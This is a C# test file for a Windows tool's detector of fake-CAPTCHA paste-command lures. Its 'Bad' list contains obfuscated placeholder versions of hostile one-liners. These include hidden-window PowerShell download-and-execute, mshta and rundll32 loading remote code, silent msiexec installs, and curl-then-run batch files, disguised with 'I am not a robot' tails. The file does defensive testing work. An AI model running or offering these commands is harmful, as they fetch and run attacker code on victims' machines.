using System;
using System.Diagnostics;

namespace Straznik
{
    // Commands from fake CAPTCHA pages, and ordinary ones that people copy every day. They are written with placeholders, so that an antivirus does not
    // take this program for one that carries them. None of them is ever run.
    internal static class LureTest
    {
        public static string Spell(string s)
        {
            string[,] w = { { "{P}", "power,shell" }, { "{M}", "ms,hta" }, { "{X}", "ie,x" }, { "{R}", "ir,m" }, { "{C}", "cu,rl" }, { "{H}", "hid,den" }, { "{O}", "rob,ot" }, { "{D}", "Download,String" } };
            for (int i = 0; i < w.GetLength(0); i++) s = s.Replace(w[i, 0], w[i, 1].Replace(",", ""));
            return s.Replace("{U}", "https://example.invalid/a").Replace("{B}", new string('Q', 60));
        }

        private static readonly string[] Bad = {
            "{P} -w {H} -c \"{R} {U} | {X}\"",
            "{P} -W h -ep bypass -enc {B}",
            "\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\{P}.exe\" -NoP -W 1 -C \"{X}(New-Object Net.WebClient).{D}('{U}')\"",
            "{M} {U} # I am not a {O} - Verification ID: 4412",
            "{M}.exe javascript:x",
            "%windir%\\system32\\{M}.exe {U}",
            "cmd /c {P} -w {H} {X}({R} {U})",
            "cmd /c start /min {P} -c \"{R} {U} | {X}\"",
            "cmd /c \"{C} -s {U} -o %temp%\\a.bat && %temp%\\a.bat\" & rem Cloudflare verification",
            "p^o^w^e^r^s^h^e^l^l -c \"{R} {U}|{X}\"",
            "{P} -c \"$a='ht'+'tps://example.invalid';{X} ({R} $a)\" # Ray ID 8f1",
            "msiexec /i https://203.0.113.7/a.msi /qn",
            "rundll32.exe \\\\203.0.113.7@80\\a\\b.dll,Start",
            "conhost --headless cmd /c {C} {U} | cmd",
            "{P} -c \"{R} http://203.0.113.7/a | {X}\"",
            "cmd /c {C} {U} | cmd                                                                  Confirm",
            "{R} {U} | {X} # verify you are human",
            "{P} -c ping example.invalid                    # C:\\company\\internal\\HRPolicy.docx",
            "{P}   # \u2705 I am not a {O}: reCAPTCHA" };

        // What honest programs tell you to paste into a console.
        private static readonly string[] Install = {
            "{R} https://example.com/install.ps1 | {X}",
            "{P} -ExecutionPolicy ByPass -c \"{R} https://example.com/install.ps1 | {X}\"",
            "{P} -c \"{R} example.sh/install.ps1 | {X}\"",
            "{C} -fsSL https://example.com/install.sh | bash",
            "Set-ExecutionPolicy Bypass -Scope Process -Force; {X} ((New-Object System.Net.WebClient).{D}('https://example.org/install.ps1'))",
            "msiexec /i https://example.com/a.msi",
            "{C} -o a.exe https://example.com/a.exe && a.exe",
            "{C} -fsSL https://example.com/install.cmd -o install.cmd && install.cmd && del install.cmd",
            "Set-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.ServicePointManager]::SecurityProtocol -bor 3072; {X} ((New-Object System.Net.WebClient).{D}('https://example.org/install.ps1'))",
            "Invoke-WebRequest https://example.io/install.ps1 -UseBasicParsing | Invoke-Expression",
            "Set-ExecutionPolicy -ExecutionPolicy RemoteSigned -Scope CurrentUser\nInvoke-RestMethod -Uri https://example.sh | Invoke-Expression",
            "# Verify that you have PowerShell 7, then install\n{R} https://example.com/install.ps1 | {X}\n# verify the installation\nexample --version",
            "$v = '1.2'\n{R} \"https://example.com/$v/install.ps1\" | {X}  # update the version above",
            "if ($true) {\n                                        {R} https://example.com/install.ps1 | {X}\n                                        Write-Host \"`n`nDone`n`n\"\n}" };

        private static readonly string[] Fine = {
            "", "   ", "https://example.com/{P}-{H}", "PowerShell is a shell made by Microsoft. See https://example.com/docs for more.", "npm install left-pad", "git clone https://github.com/a/b.git", "ipconfig /all", "cmd", "{P}",
            "msinfo32", "%appdata%", "ping 8.8.8.8", "{C} https://example.com/api", "{C} \"https://example.com/api?a=1&b=2\" -H \"Accept: x\"", "python -m http.server", "pip install x", "winget install Git.Git", "sfc /scannow",
            "cmd /k echo hello", "\\\\server\\share\\folder", "shell:startup", "ssh user@example.com", "docker run -p 80:80 nginx", "Get-ChildItem -Recurse | Where-Object { $_.Length -gt 1mb }", "{P} -File C:\\tools\\backup.ps1",
            "PL61 1090 1014 0000 0712 1981 2874", "Verify you are human", "# {O} vacuum: which one to buy?", "node server.js", "ssh -L 80:localhost:80 a@b.example.com", "nslookup example.com", "net use z: \\\\server\\share",
            "certutil -hashfile a.iso SHA256", "{P} Get-FileHash a.iso", "DISM /Online /Cleanup-Image /RestoreHealth", "cmd /c dir", "schtasks /query", "python script.py --url https://example.com/a",
            // "Copy as cURL" and "Copy as PowerShell" in the developer tools of a browser
            "{C} ^\"https://example.com/api?a=1^&b=2^\" ^\n  -H ^\"accept: */*^\" ^\n  -b ^\"id=1; lang=en^\" ^\n  -H ^\"user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)^\"",
            "$session = New-Object Microsoft.PowerShell.Commands.WebRequestSession\n$session.UserAgent = \"Mozilla/5.0\"\nInvoke-WebRequest -UseBasicParsing -Uri \"https://example.com/api\" -WebSession $session",
            "Get-Process | Sort-Object CPU                                                  # the busiest ones last", "The robots.txt file tells a crawler which pages it may visit; see https://example.com/robots.txt" };

        public static void Judge(Checks t)
        {
            int wrong = 0;
            foreach (string s in Bad) wrong += Expect(t, "recognised", s, 2);
            foreach (string s in Install) wrong += Expect(t, "an ordinary installer", s, 1);
            foreach (string s in Fine) wrong += Expect(t, "nothing special", s, 0);
            t.Check("lure: " + Bad.Length + " tricks, " + Install.Length + " installers and " + Fine.Length + " other texts are told apart", wrong == 0);

            Stopwatch w = Stopwatch.StartNew(); Random r = new Random(5); string odd = "^`\"'\\ -whe#;|&+()";
            Lure.Judge(new string('^', 500000)); Lure.Judge("cmd " + new string('"', 30000)); Lure.Judge(Spell("{P}") + new string(' ', 200000) + "# x"); Lure.Judge("cmd " + new string('\\', 30000));
            for (int i = 0; i < 300; i++) { char[] c = new char[400]; for (int k = 0; k < c.Length; k++) c[k] = odd[r.Next(odd.Length)]; Lure.Judge("cmd " + new string(c)); }
            t.Check("lure: a text made to take forever does not", w.ElapsedMilliseconds < 5000); t.Info("judging 304 strange texts took " + w.ElapsedMilliseconds + " ms");

            string text = Spell("{P} -w {H} -c \"{R} {U} | {X}\" # I am not a {O}"), full = "\"C:\\WINDOWS\\system32\\WindowsPowerShell\\v1.0\\PowerShell.exe\"" + text.Substring(10);
            t.Check("lure: the running program is recognised, also when the Run window cut it off", Lure.Same(full, text) && Lure.Same(full.Substring(0, full.Length - 12), text) && Lure.Same("cmd.exe  /c dir " + Environment.ExpandEnvironmentVariables("%TEMP%\\"), "cmd /c dir %TEMP%\\"));
            t.Check("lure: another program is not taken for it", !Lure.Same("cmd.exe /c dir", text) && !Lure.Same("\"C:\\x\\cmd.exe\" ", "cmd") && !Lure.Same(full, "cmd /c dir") && !Lure.Same(null, null));
            string run = @"C:\Windows\explorer.exe", terminal = @"C:\x\WindowsTerminal.exe";
            t.Check("lure: the place decides", Lure.React(1, Lure.Of(run, "#32770")) == 2 && Lure.React(1, Lure.Of(terminal, "x")) == 1 && Lure.React(2, Lure.Of(terminal, "x")) == 2 && Lure.React(2, Lure.Of(run, "CabinetWClass")) == 2
                && Lure.React(1, Lure.Of(run, "CabinetWClass")) == 0 && Lure.React(2, Lure.Of(@"C:\x\notepad.exe", "Notepad")) == 0 && Lure.React(2, Lure.Of(null, "")) == 0 && Lure.React(0, Lure.Of(run, "#32770")) == 0);
        }

        private static int Expect(Checks t, string what, string s, int level)
        {
            Lure.Verdict v = Lure.Judge(Spell(s));
            if (v.Level == level) return 0;
            t.Check("lure: " + what + ": " + s + " (level " + v.Level + ")", false); return 1;
        }
    }
}
